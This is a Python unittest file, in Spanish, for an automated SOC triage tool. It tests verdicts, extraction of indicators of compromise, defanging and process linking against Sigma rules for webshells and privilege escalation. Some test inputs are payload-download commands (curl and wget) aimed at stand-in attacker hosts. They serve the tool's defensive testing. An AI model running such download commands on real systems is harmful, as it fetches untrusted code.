"""Pruebas del triage automatizado (Fases 4 y 8): indicadores, veredicto, defang, enlaces por PID y archivos de salida."""
import copy
import re
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import helpers as h  # noqa: E402
from helpers import te, vd  # noqa: E402

ATAQUE, BENIGNO = h.cargar(h.ATAQUE), h.cargar(h.BENIGNO)
SIN_DEFANG = re.compile(r"\b\d{1,3}(?:\.\d{1,3}){3}\b|https?://|\b[\w-]+\.corp\.example\b")
REGLAS_POR_EVENTO = {  # qué regla alerta en cada evento del ataque (el resto no tiene alerta)
    "ATK-002": "webshell_script_in_uploads", "ATK-003": "webserver_spawns_shell", "ATK-004": "webserver_spawns_shell",
    "ATK-005": "webserver_spawns_shell", "ATK-006": "webserver_spawns_shell", "ATK-008": "sudo_by_web_account",
    "ATK-009": "cron_unexpected_writer", "ATK-010": "hidden_binary_in_tmp",
}


def triage(*args, **kwargs):
    return h.ejecutar("automation/triage_enricher.py", *args, **kwargs)


def filas_de_la_linea_de_tiempo(informe):
    """{ID del evento: celda 'Alerta (regla)'} de la tabla de la línea de tiempo del informe."""
    filas = {}
    for linea in informe.splitlines():
        celdas = [c.strip() for c in linea.strip().strip("|").split("|")]
        if re.fullmatch(r"\d\d:\d\d:\d\d", celdas[0]) and len(celdas) == 6:
            filas[celdas[1]] = celdas[5]
    return filas


def eventos_de_texto(*textos, **extra):
    """Eventos mínimos cuyo CommandLine es cada texto, para probar la extracción de indicadores."""
    return [dict({"EventRecordID": f"T-{i}", "CommandLine": t}, **extra) for i, t in enumerate(textos, 1)]


class TestVeredicto(unittest.TestCase):
    def test_el_ataque_es_un_verdadero_positivo(self):
        codigo, salida, _ = triage()
        self.assertEqual(codigo, 0)
        self.assertIn("**VERDADERO POSITIVO** | confianza alta | prioridad crítica", salida)
        self.assertIn("Motivo: las reglas alertaron en 8 evento(s) y 2 indicador(es) son maliciosos según la intel local.", salida)
        self.assertIn("| Eventos con alerta | 8 de 10 |", salida)
        self.assertIn("| Reglas | 5 reglas Sigma: `cron_unexpected_writer`, `webshell_script_in_uploads`, "
                      "`hidden_binary_in_tmp`, `sudo_by_web_account`, `webserver_spawns_shell` |", salida)
        self.assertIn("| Técnicas ATT&CK de las reglas | T1053.003, T1505.003, T1564.001, T1548.003, T1059.004 |", salida)

    def test_el_baseline_es_benigno(self):
        codigo, salida, _ = triage("--events", h.BENIGNO)
        self.assertEqual(codigo, 0)
        self.assertIn("**BENIGNO PROBABLE** | confianza media | prioridad baja", salida)
        self.assertIn("Motivo: no hay alertas ni indicadores maliciosos o sospechosos.", salida)
        self.assertIn("| Eventos con alerta | 0 de 25 |", salida)
        self.assertEqual({celda for celda in filas_de_la_linea_de_tiempo(salida).values()}, {""})

    def test_cada_evento_dice_que_regla_alerto(self):
        filas = filas_de_la_linea_de_tiempo(triage()[1])
        self.assertEqual(len(filas), 10)
        self.assertEqual({k: v for k, v in filas.items() if v}, {k: f"`{n}`" for k, n in REGLAS_POR_EVENTO.items()})

    def test_el_triage_y_el_validador_alertan_en_los_mismos_eventos(self):
        reglas = [regla for _, regla in vd.cargar_reglas()]
        con_alerta = {e["EventRecordID"] for e, _, v in vd.puntuar(reglas, ATAQUE, "malicious") if v == "TP"}
        self.assertEqual({k for k, v in filas_de_la_linea_de_tiempo(triage()[1]).items() if v}, con_alerta)

    def test_con_una_sola_regla_el_triage_ve_menos(self):
        codigo, salida, _ = triage("--rule", h.REGLA_WEBSERVER)
        self.assertEqual(codigo, 0)
        self.assertIn("| Reglas | 1 regla Sigma: `webserver_spawns_shell` |", salida)
        self.assertIn("| Eventos con alerta | 4 de 10 |", salida)
        self.assertIn("| Técnicas ATT&CK de las reglas | T1505.003, T1059.004 |", salida)
        self.assertIn("las reglas alertaron en 4 evento(s) y 2 indicador(es)", salida)
        self.assertEqual({k for k, v in filas_de_la_linea_de_tiempo(salida).items() if v},
                         {"ATK-003", "ATK-004", "ATK-005", "ATK-006"})

    def test_la_opcion_rule_se_puede_repetir_y_acepta_carpetas(self):
        dos = [h.REGLAS_DIR / "file_event_lnx_cron_unexpected_writer.yml", h.REGLAS_DIR / "file_event_lnx_webshell_script_in_uploads.yml"]
        salida = triage("--rule", dos[0], "--rule", dos[1])[1]
        self.assertIn("| Reglas | 2 reglas Sigma: `cron_unexpected_writer`, `webshell_script_in_uploads` |", salida)
        self.assertIn("| Eventos con alerta | 2 de 10 |", salida)
        self.assertEqual(triage("--rule", h.REGLAS_DIR), triage())  # la carpeta entera es lo mismo que no decir nada

    def test_los_cinco_veredictos(self):
        casos = [
            ((4, 1, 0), "VERDADERO POSITIVO"),
            ((2, 0, 1), "VERDADERO POSITIVO PROBABLE"),
            ((1, 0, 0), "INDETERMINADO"),
            ((0, 1, 0), "ACTIVIDAD SOSPECHOSA SIN ALERTA"),
            ((0, 0, 0), "BENIGNO PROBABLE"),
        ]
        for entrada, esperado in casos:
            with self.subTest(entrada):
                self.assertEqual(te.decidir(*entrada)[0], esperado)


class TestCargaDeEventos(unittest.TestCase):
    def test_los_eventos_llegan_al_triage_sin_ground_truth(self):
        for ruta in (h.ATAQUE, h.BENIGNO):
            eventos = te.cargar_eventos(ruta)
            self.assertTrue(eventos)
            self.assertEqual([e["EventRecordID"] for e in eventos if "ground_truth" in e], [])

    def test_los_eventos_se_ordenan_por_hora(self):
        eventos = te.cargar_eventos(h.BENIGNO)
        self.assertEqual([e["UtcTime"] for e in eventos], sorted(e["UtcTime"] for e in eventos))


class TestIndicadores(unittest.TestCase):
    def test_cuantos_indicadores_salen_del_laboratorio(self):
        self.assertEqual(len(te.extraer_iocs(te.cargar_eventos(h.ATAQUE))), 7)
        self.assertEqual(len(te.extraer_iocs(te.cargar_eventos(h.BENIGNO))), 14)

    def test_una_url_con_ip_aporta_url_ip_y_ruta_pero_no_dominio(self):
        iocs = te.extraer_iocs(eventos_de_texto("curl -o /tmp/x http://198.51.100.23/payload.bin"))
        self.assertEqual(set(iocs), {("url", "http://198.51.100.23/payload.bin"), ("ip", "198.51.100.23"), ("ruta", "/tmp/x")})

    def test_una_url_con_dominio_pierde_la_puntuacion_final(self):
        iocs = te.extraer_iocs(eventos_de_texto("wget https://evil.example/x.sh."))
        self.assertEqual(set(iocs), {("url", "https://evil.example/x.sh"), ("dominio", "evil.example")})

    def test_se_ignoran_direcciones_que_no_son_indicadores(self):
        iocs = te.extraer_iocs(eventos_de_texto("ping 127.0.0.1 0.0.0.0 224.0.0.1 1.2.3.4.5 999.1.1.1"))
        self.assertEqual(iocs, {})
        self.assertEqual(te.extraer_iocs([{"EventRecordID": "T-1", "SourceIp": "10.20.0.15"}]), {})  # es el propio host

    def test_el_hash_se_normaliza_a_minusculas(self):
        mayusculas = "E848C927B863DD43A2C6D287F6057DB1125BAA9408AB2F72BA3CBF57668C5E3B"
        iocs = te.extraer_iocs([{"EventRecordID": "T-1", "Hashes": "SHA256=" + mayusculas}])
        self.assertEqual(set(iocs), {("sha256", mayusculas.lower())})


class TestRootTrasLasAlertas(unittest.TestCase):
    def test_el_salto_a_root_solo_cuenta_si_la_primera_alerta_no_era_de_root(self):
        eventos = te.cargar_eventos(h.ATAQUE)
        self.assertTrue(te.hubo_root_tras_alertas(eventos, {"ATK-002": ["webshell_script_in_uploads"]}))  # un dict sirve
        self.assertTrue(te.hubo_root_tras_alertas(eventos, {"ATK-003", "ATK-009"}))  # y un conjunto también
        self.assertTrue(te.hubo_root_tras_alertas(eventos, {"ATK-008"}))
        self.assertFalse(te.hubo_root_tras_alertas(eventos, {"ATK-009", "ATK-010"}))  # la primera alerta ya es de root
        self.assertFalse(te.hubo_root_tras_alertas(eventos, {}))
        hasta_sudo = [e for e in eventos if e["EventRecordID"] <= "ATK-008"]  # sin eventos de root después
        self.assertFalse(te.hubo_root_tras_alertas(hasta_sudo, {"ATK-003"}))

    def test_el_informe_solo_avisa_del_salto_a_root_cuando_ocurrio(self):
        aviso = "Hubo actividad como root después de las alertas"
        self.assertIn(aviso, triage()[1])
        self.assertIn(aviso, triage("--rule", h.REGLA_WEBSERVER)[1])
        self.assertNotIn(aviso, triage("--rule", h.REGLAS_DIR / "proc_creation_lnx_hidden_binary_in_tmp.yml")[1])

    def test_las_tecnicas_de_las_reglas_salen_sin_repetir_y_en_orden(self):
        self.assertEqual(te.tecnicas_de_las_reglas(vd.cargar_reglas()),
                         ["T1053.003", "T1505.003", "T1564.001", "T1548.003", "T1059.004"])


class TestEnlacesPorPid(unittest.TestCase):
    def test_enlaces_del_ataque(self):
        enlaces = te.enlaces_por_pid(te.cargar_eventos(h.ATAQUE))
        self.assertEqual(enlaces, {"ATK-003": "ATK-002", "ATK-004": "ATK-002", "ATK-005": "ATK-002",
                                   "ATK-006": "ATK-002", "ATK-008": "ATK-007"})

    def evento(self, id_, hora, pid, padre, computer="web01"):
        return {"EventRecordID": id_, "UtcTime": f"2026-11-18T10:{hora}.000Z", "Computer": computer,
                "ProcessId": pid, "ParentProcessId": padre}

    def test_el_padre_debe_estar_dentro_de_la_ventana_y_en_el_mismo_host(self):
        padre = self.evento("P", "00:00", 100, 1)
        self.assertEqual(te.enlaces_por_pid([padre, self.evento("H", "05:00", 200, 100)]), {"H": "P"})
        self.assertEqual(te.enlaces_por_pid([padre, self.evento("H", "11:00", 200, 100)]), {})  # más de 10 minutos
        self.assertEqual(te.enlaces_por_pid([padre, self.evento("H", "05:00", 200, 100, computer="web02")]), {})

    def test_si_el_pid_se_reutiliza_se_elige_el_padre_mas_reciente(self):
        viejo, nuevo = self.evento("P1", "00:00", 100, 1), self.evento("P2", "04:00", 100, 1)
        self.assertEqual(te.enlaces_por_pid([viejo, nuevo, self.evento("H", "05:00", 200, 100)]), {"H": "P2"})


class TestInformes(unittest.TestCase):
    def test_ninguna_ip_url_ni_dominio_sale_sin_defang(self):
        for argumentos in ((), ("--events", h.BENIGNO)):
            with self.subTest(argumentos):
                salida = triage(*argumentos)[1]
                self.assertEqual(SIN_DEFANG.findall(salida), [])
                self.assertIn("[.]", salida)

    def test_ground_truth_no_cambia_el_informe(self):
        sin_etiqueta = [{k: v for k, v in e.items() if k != "ground_truth"} for e in ATAQUE]
        volteada = copy.deepcopy(ATAQUE)
        for e in volteada:
            e["ground_truth"] = {"label": "benign", "techniques": ["T9999"], "tactic": "Nada"}
        informes = []
        with tempfile.TemporaryDirectory() as carpeta:
            for nombre, datos in (("original", ATAQUE), ("sin", sin_etiqueta), ("volteada", volteada)):
                (Path(carpeta) / nombre).mkdir()  # mismo nombre de archivo en cada carpeta: el informe lo menciona
                informes.append(triage("--events", h.guardar_json(Path(carpeta) / nombre, "eventos.json", datos))[1])
        self.assertEqual(informes[0], informes[1])
        self.assertEqual(informes[0], informes[2])

    def test_no_publica_rutas_personales(self):
        with tempfile.TemporaryDirectory() as carpeta:
            _, salida, _ = triage("--events", h.guardar_json(carpeta, "eventos.json", ATAQUE))
        self.assertIn("| Telemetría | `eventos.json`", salida)
        self.assertNotIn(carpeta, salida)

    def test_da_lo_mismo_desde_donde_se_ejecute(self):
        with tempfile.TemporaryDirectory() as carpeta:
            self.assertEqual(triage(cwd=carpeta), triage())


class TestArchivoDeSalida(unittest.TestCase):
    def test_output_crea_carpetas_no_sobrescribe_y_force_si(self):
        with tempfile.TemporaryDirectory() as carpeta:
            destino = Path(carpeta) / "nueva" / "informe.md"
            codigo, salida, _ = triage("--output", destino)
            self.assertEqual(codigo, 0)
            self.assertIn("Informe guardado", salida)
            contenido = destino.read_bytes()
            self.assertNotIn(b"\r\n", contenido)  # siempre saltos LF, también en Windows
            self.assertEqual(contenido.decode("utf-8").rstrip("\n"), triage()[1].rstrip("\n"))

            destino.write_text("lo mío", encoding="utf-8")
            codigo, _, error = triage("--output", destino)
            self.assertEqual(codigo, 2)
            self.assertIn("ya existe", error)
            self.assertEqual(destino.read_text(encoding="utf-8"), "lo mío")

            self.assertEqual(triage("--output", destino, "--force")[0], 0)
            self.assertNotEqual(destino.read_text(encoding="utf-8"), "lo mío")


class TestErrores(unittest.TestCase):
    def test_entradas_invalidas_dan_codigo_2_y_un_mensaje(self):
        intel = h.cargar(h.INTEL)
        intel["ips"]["198.51.100.23"]["veredicto"] = "terrible"
        with tempfile.TemporaryDirectory() as carpeta:
            casos = {
                "eventos inexistentes": ("--events", Path(carpeta) / "no.json"),
                "evento sin UtcTime": ("--events", h.guardar_json(carpeta, "a.json", [{"EventRecordID": "X"}])),
                "lista vacía": ("--events", h.guardar_json(carpeta, "b.json", [])),
                "veredicto de intel inválido": ("--intel", h.guardar_json(carpeta, "c.json", intel)),
                "regla inexistente": ("--rule", Path(carpeta) / "no.yml"),
                "carpeta sin reglas": ("--rule", carpeta),
            }
            for nombre, argumentos in casos.items():
                with self.subTest(nombre):
                    codigo, _, error = triage(*argumentos)
                    self.assertEqual(codigo, 2)
                    self.assertTrue(error.startswith("Error:"), error)


if __name__ == "__main__":
    unittest.main()
